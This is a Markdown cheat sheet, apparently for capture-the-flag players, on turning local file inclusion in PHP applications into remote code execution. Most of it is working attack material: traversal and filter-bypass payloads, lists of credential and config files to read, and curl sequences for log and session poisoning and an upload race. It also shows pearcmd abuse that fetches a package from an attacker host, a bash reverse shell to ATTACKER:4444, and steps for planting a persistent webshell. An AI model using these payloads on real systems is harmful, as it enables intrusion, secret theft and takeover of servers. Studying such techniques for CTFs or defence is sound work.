# LFI

## Try

```text
../../../../flag.txt
..././..././flag.txt
..%2f..%2f..%2fflag.txt
%252e%252e%252f%252e%252e%252fflag.txt
....//....//....//flag.txt
..;/..;/..;/flag.txt
..%5c..%5c..%5cflag.txt
/proc/self/cwd/flag.txt
/proc/1/root/flag.txt
```

## Traversal

```text
/?file=/flag.txt
/?file=/etc/passwd
/?file=/proc/self/environ
/?file=/proc/self/cmdline
/?file=/app/.env
/?file=/var/www/html/.env
/?file=/var/log/nginx/access.log
/?file=php://filter/convert.base64-encode/resource=index.php
/?file=php://filter/convert.base64-encode/resource=/flag.txt
/?file=php://filter/zlib.deflate/convert.base64-encode/resource=/flag.txt
/?file=/proc/self/fd/0
/?file=/proc/self/fd/1
/?file=/proc/self/fd/2
/?file=/proc/self/fd/3
```

* Basic:\
  `/etc/passwd`, `../../../../etc/passwd`
* PHP Wrapper:\
  `?page=php://filter/convert.base64-encode/resource=index.php`

[https://hackmd.io/@LightSheng/ByrFtyaQp](https://hackmd.io/@LightSheng/ByrFtyaQp)<br>

## Find PHP Gadgets

```bash
docker compose up -d
docker compose exec app sh -lc 'find / -name "*.php" 2>/dev/null | head -100'
docker compose exec app sh -lc 'find / -writable -type d 2>/dev/null | head -100'
docker compose exec app sh -lc 'ls -la /proc/self/fd /tmp /var/tmp /dev/shm 2>/dev/null'
```

```text
/usr/local/lib/php/pearcmd.php
/usr/local/lib/php/peclcmd.php
/var/log/nginx/access.log
/proc/self/environ
```

## High-Value Read Targets

Generic:

```text
/flag
/flag.txt
/readflag
/app/flag.txt
/home/ctf/flag.txt
/etc/passwd
/etc/hostname
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/proc/self/cwd
/proc/self/root
/proc/self/mountinfo
/proc/self/fd/0
/proc/self/fd/1
/proc/self/fd/2
/proc/self/fd/3
```

PHP:

```text
/var/www/html/index.php
/var/www/html/config.php
/var/www/html/.env
/var/www/html/composer.json
/var/www/html/vendor/autoload.php
/usr/local/etc/php/conf.d/docker-php-ext-*.ini
/usr/local/etc/php/php.ini
```

Python:

```text
/app/app.py
/app/main.py
/app/config.py
/app/requirements.txt
/app/pyproject.toml
/app/instance/config.py
```

Node:

```text
/app/server.js
/app/app.js
/app/index.js
/app/package.json
/app/package-lock.json
/app/.env
```

Java/Spring:

```text
/app/src/main/resources/application.properties
/app/src/main/resources/application.yml
/app/target/classes/application.properties
/app/target/classes/application.yml
```

## Bypass

```text
....//....//....//flag.txt
..././..././..././flag.txt
..%2f..%2f..%2fflag.txt
%252e%252e%252fetc%252fpasswd
..\..\..\flag.txt
/var/www/images/../../../etc/passwd
../../../etc/passwd%00.png
....\/....\/....\/etc/passwd
%2e%2e/%2e%2e/%2e%2e/etc/passwd
%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows/win.ini
..%c0%af..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd
```

Prefix/suffix filters:

```text
# App prepends /var/www/html/pages/
../../../etc/passwd
/proc/self/cwd/index.php

# App appends .php
php://filter/convert.base64-encode/resource=index
../../../etc/passwd%00
../../../etc/passwd/.            # if normalize/open accepts directory-ish suffix
../../../etc/passwd%2f..%2f..%2f

# App blocks "../"
....//....//....//etc/passwd
..././..././..././etc/passwd
..%252f..%252f..%252fetc/passwd

# App requires extension/image path
shell.php%00.jpg
php://filter/convert.base64-encode/resource=shell.jpg
zip://upload.jpg%23shell.php
```

Windows:

```text
C:\Windows\win.ini
C:/Windows/win.ini
..\..\..\Windows\win.ini
C:\xampp\htdocs\index.php
C:\inetpub\wwwroot\web.config
```

## Read After LFI

1. App source: routes, templates, middleware, validators.
2. Config: `.env`, `config.py`, `settings.py`, `application.yml`, `composer.json`.
3. Secrets: Flask/Django secret, JWT secret, Rails `secret_key_base`.
4. Runtime: `/proc/self/environ`, `/proc/self/cmdline`, `/proc/self/cwd`.
5. Writable targets: access logs, uploads, temp folders, session files.

```text
/?file=/app/app.py
/?file=/app/config.py
/?file=/app/package.json
/?file=/var/www/html/index.php
/?file=/var/www/html/composer.json
```

## LFI2RCE Checklist

```text
Can include php://input? POST raw PHP.
Can include data://? Inline base64 PHP.
Can include uploaded file? Upload polyglot/image with PHP.
Can include log file? Poison User-Agent / request path.
Can include session file? Poison session variable / upload progress.
Can include /proc/self/environ? Poison User-Agent env on CGI/FPM setups.
Can include /proc/self/fd/N? Race temp uploads or find open log/tmp fd.
Can include pearcmd/peclcmd? Write file or run tests.
Can include phar://? Trigger metadata deserialization via file functions.
```

## LFI2RCE via Access Logs (User-Agent Poisoning)

The classic log-poisoning chain is:

```text
attacker-controlled header -> web server appends it to access.log -> LFI includes access.log -> PHP executes the payload in the log line
```

It works because `include()`/`require()` parse a file as PHP regardless of its extension. The log does not need to end in `.php`; it only needs to contain a valid PHP tag and be readable by the PHP process.

### 1. Find a Log the PHP User Can Read

Start with the defaults, then confirm with a unique marker. Do not assume the first path is the live log.

```text
/var/log/nginx/access.log
/var/log/nginx/error.log
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/httpd/access_log
/var/log/httpd/error_log
/usr/local/apache/log/error_log
/usr/local/apache2/log/error_log
/var/log/php-fpm.log
/var/log/php7.4-fpm.log
/var/log/php8.2-fpm.log
/var/log/php-fpm/error.log
/var/log/auth.log
/var/log/secure
/var/log/vsftpd.log
```

Discover the real path from config or runtime files:

```text
/etc/nginx/nginx.conf
/etc/nginx/sites-enabled/default
/etc/nginx/conf.d/*.conf
/etc/apache2/apache2.conf
/etc/apache2/sites-enabled/000-default.conf
/etc/httpd/conf/httpd.conf
/etc/httpd/conf.d/*.conf
/usr/local/nginx/conf/nginx.conf
/proc/self/mountinfo
/proc/1/cmdline
```

Confirm the log is both live and includable:

```bash
MARK="LFI_MARK_$(date +%s)"
curl -s -A "$MARK" 'http://TARGET/' -o /dev/null

for p in \
  /var/log/nginx/access.log \
  /var/log/apache2/access.log \
  /var/log/httpd/access_log \
  /var/log/nginx/error.log; do
  echo "== $p"
  curl -sG 'http://TARGET/' --data-urlencode "file=$p" | grep -F "$MARK" \
    && echo "HIT: $p"
done
```

If the include returns the whole log, search the response for the marker instead of printing everything. A log that exists but is unreadable, rotated, or outside `open_basedir` will not contain the marker.

### 2. Check That PHP Tags Survive the Log Format

Read the last lines through the LFI and look at the raw bytes:

```bash
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' | tail -n 5
```

You want to see a literal `<?=...?>` or `<?php ... ?>`. If the tag is stored as `&lt;?=`, `%3C?=`, `\x3C?=`, or split across lines, PHP will not execute it. Try another header or log.

Default Nginx and Apache combined logs escape only quotes, backslashes, and control characters. `<`, `>`, `?`, `$`, and backticks usually survive:

```text
Nginx combined:
203.0.113.5 - - [19/Dec/2026:12:00:00 +0000] "GET / HTTP/1.1" 200 612 "-" "<?=system($_GET[0])?>"

Apache combined:
203.0.113.5 - - [19/Dec/2026:12:00:00 +0000] "GET / HTTP/1.1" 200 612 "-" "<?=system($_GET[0])?>"
```

Avoid double quotes in the payload. Both servers commonly log `"` as `\"`, which turns valid PHP into a parse error. Prefer quote-free payloads:

```php
<?=system($_GET[0])?>
<?=`$_GET[0]`?>
<?=print_r(scandir('/'))?>
<?=file_get_contents('/flag')?>
<?php $f=$_GET[0];$f($_GET[1]);?>
```

`<?=` is always available in modern PHP, even when `short_open_tag=Off`. Use `<?php` only when you specifically need the long tag.

### 3. Poison the Log

`User-Agent` is the most reliable field because it is logged raw by default and rarely URL-decoded:

```bash
curl -s -A '<?=system($_GET[0])?>' 'http://TARGET/' -o /dev/null
```

Alternatives when `User-Agent` is filtered, truncated, or not logged:

```bash
# Referer
curl -s -e '<?=system($_GET[0])?>' 'http://TARGET/' -o /dev/null

# Request target / path (use --request-target to avoid client-side encoding)
curl -s --request-target '/<?=system($_GET[0])?>' 'http://TARGET/' -o /dev/null

# Basic auth username, when the log format includes %u
curl -s -u '<?=system($_GET[0])?>:x' 'http://TARGET/' -o /dev/null

# X-Forwarded-For, only if the log format includes it
curl -s -H 'X-Forwarded-For: <?=system($_GET[0])?>' 'http://TARGET/' -o /dev/null
```

Path poisoning is less reliable: many clients and servers reject or percent-encode `<` and `?` in the request target. Use it when the access log records `$request` and the server accepts the raw path.

### 4. Include the Log and Execute

```bash
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' \
  --data-urlencode '0=id'
```

If the payload uses two parameters:

```bash
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' \
  --data-urlencode '0=system' \
  --data-urlencode '1=id'
```

The command output is mixed into the log output. Search for it:

```bash
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' \
  --data-urlencode '0=id' | grep -a 'uid='
```

Complete request-to-RCE example:

```bash
# 0. Confirm LFI
curl -sG 'http://TARGET/' --data-urlencode 'file=/etc/passwd' | head

# 1. Poison
curl -s -A '<?=system($_GET[0])?>' 'http://TARGET/' -o /dev/null

# 2. Execute
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' \
  --data-urlencode '0=id'

# 3. Persist a webshell, then use it
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/log/nginx/access.log' \
  --data-urlencode '0=echo PD9waHAgc3lzdGVtKCRfR0VUWzBdKTs/Pg==|base64 -d>/var/www/html/s.php'
curl -s 'http://TARGET/s.php?0=id'
```

The base64 string decodes to `<?php system($_GET[0]);?>`. Persist quickly: log rotation, container restarts, and cleanup can remove the poisoned line.

### Other Poisonable Logs

```bash
# SSH auth log: the username is written to auth.log/secure on failed logins
ssh '<?=system($_GET[0])?>'@TARGET
curl -sG 'http://TARGET/' --data-urlencode 'file=/var/log/auth.log' --data-urlencode '0=id'

# FTP username, if vsftpd logs it
ftp '<?=system($_GET[0])?>'@TARGET

# Local mail: send a message with the payload in the body
# then include /var/mail/USER or /var/spool/mail/USER
```

PHP error logs can also work: trigger a warning whose message includes your payload, then include the file configured by `error_log` (check `phpinfo()` or `ini_get('error_log')`). The payload must survive the error-message formatting.

`/proc/self/environ` is a different primitive. On classic CGI setups the request headers become environment variables, so `User-Agent: <?=...?>` can appear there. On `mod_php` and PHP-FPM the environment is normally fixed at worker start, so do not expect per-request headers in `/proc/self/environ`.

### Caveats

```text
The log must be readable by the PHP user (www-data, nginx, apache, ...).
On Debian/Ubuntu, Apache/Nginx logs are often root:adm 0640; the PHP user may not be in adm.
open_basedir, SELinux, AppArmor, or container mounts may block /var/log.
Docker/Kubernetes often send access logs to stdout, so there is no log file to include.
If the app appends ".php" to the include path, access.log.php does not exist.
include_once() caches the realpath; a second include of the same log may be skipped.
Log rotation creates access.log.1; re-poison after rotation.
A huge log is still parsed; it may be slow, so grep the response instead of printing it.
If tags are HTML-escaped or URL-encoded, this log will not execute PHP; try another field or log.
```

See [PHP](php.md) for wrappers and webshell variants, and [SSRF](ssrf.md) for reaching an internal PHP-FPM listener when the log path is not available.

## LFI2RCE via Sessions

PHP session paths:

```text
/var/lib/php/sessions/sess_<PHPSESSID>
/var/lib/php/session/sess_<PHPSESSID>
/var/lib/php5/sess_<PHPSESSID>
/tmp/sess_<PHPSESSID>
```

Check `session.save_path` in `phpinfo()` or `ini_get('session.save_path')`; the default varies by distribution and PHP version.

Poison a session value (only works when the app writes your input into `$_SESSION`):

```bash
curl -s 'http://TARGET/' -H 'Cookie: PHPSESSID=pwn' \
  --data-urlencode 'name=<?=system($_GET[0])?>'
curl -sG 'http://TARGET/' \
  --data-urlencode 'file=/var/lib/php/sessions/sess_pwn' \
  --data-urlencode '0=id'
```

### Upload Progress Race

`PHP_SESSION_UPLOAD_PROGRESS` creates a session file even when the app never calls `session_start()`, provided `session.upload_progress.enabled=On`. The progress field must appear before the file field. `session.upload_progress.cleanup=On` is the default and removes the data as soon as the upload finishes, so include the session file while the upload is still in progress:

```bash
head -c 1048576 /dev/zero > /tmp/big.bin

curl -s 'http://TARGET/' \
  -H 'Cookie: PHPSESSID=pwn' \
  -F 'PHP_SESSION_UPLOAD_PROGRESS=<?=system($_GET[0])?>' \
  -F 'file=@/tmp/big.bin' \
  --limit-rate 10k >/dev/null &

for i in $(seq 1 100); do
  curl -sG 'http://TARGET/' \
    --data-urlencode 'file=/var/lib/php/sessions/sess_pwn' \
    --data-urlencode '0=id' | grep -a 'uid=' && break
done
wait
```

If the session file is not at that path, use the `session.save_path` from `phpinfo()`. With `session.use_strict_mode=1`, PHP may reject the supplied ID; read the `Set-Cookie` from the upload request and use the generated `PHPSESSID`. Nginx or a reverse proxy may buffer the whole upload before PHP sees it, which breaks the race.

## LFI2RCE via pearcmd / peclcmd

Works when LFI can include PEAR/PECL helper PHP and query args are parsed as CLI argv.

### Find Utility

```text
/?file=/usr/local/lib/php/peclcmd.php
/?file=/usr/local/lib/php/pearcmd.php
/?file=../../../../usr/local/lib/php/peclcmd.php
/?file=..././..././..././usr/local/lib/php/peclcmd.php
```

### Install Package Webshell

```text
/?+install+--force+--installroot+/tmp/pwn+http://ATTACKER/shell.tgz+&file=../../../../usr/local/lib/php/peclcmd.php
/?file=/tmp/pwn/usr/local/lib/php/PKG-1.0.0/PKG.php&cmd=id
```

### Write PHP With config-create

```text
/?+config-create+/<?=system($_GET[0]);?>+/tmp/s.php&file=../../../../usr/local/lib/php/pearcmd.php
/?file=/tmp/s.php&0=id
```

### run-tests One Shot

```bash
cmd="bash -c 'sh -i >& /dev/tcp/ATTACKER/4444 0>&1'"
curl "http://TARGET/?+run-tests+-i+-r\"system(hex2bin('$(printf %s "$cmd" | xxd -p -c 256)'));\"+/usr/local/lib/php/test/Console_Getopt/tests/bug11068.phpt&file=../../../../usr/local/lib/php/peclcmd.php"

```

## LFI2RCE via php filter chain

Use [PHP](php.md) for wrappers, filter chains, and webshell variants.

## CVE-Class PHP LFI Gadgets

Names to remember/search:

```text
PHP-CGI argument injection:
  CVE-2012-1823 classic php-cgi arg injection.
  CVE-2024-4577 Windows best-fit php-cgi arg injection.
  Not really LFI; useful when PHP-CGI parses query string as command flags.

PHP filter / iconv CNEXT:
  CVE-2024-2961 glibc iconv ISO-2022-CN-EXT bug.
  Can upgrade some PHP file-read / php://filter primitives to RCE.

pearcmd / peclcmd:
  Include PEAR helper scripts and abuse query string as argv to write/run PHP.

PHAR metadata:
  File functions touching phar:// can trigger unserialize if gadgets exist.
```

Decision:

```text
Can only include PHP? Try php://input, data://, sessions, logs, pearcmd.
Can only read files but php://filter works? Check CNEXT / CVE-2024-2961.
Can hit php-cgi directly? Check `?-s`, `?-d`, `%ADd`.
Can call file_exists/getimagesize on user path? Check phar:// deserialization.
```

## References

* [HackTricks LFI](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
* [PHP manual: session upload progress](https://www.php.net/manual/en/session.upload-progress.php)
* [Advanced pearcmd notes](https://hackmd.io/@LightSheng/ByrFtyaQp)
* [LFI RCE Cheat Sheet](https://github.com/RoqueNight/LFI---RCE-Cheat-Sheet)
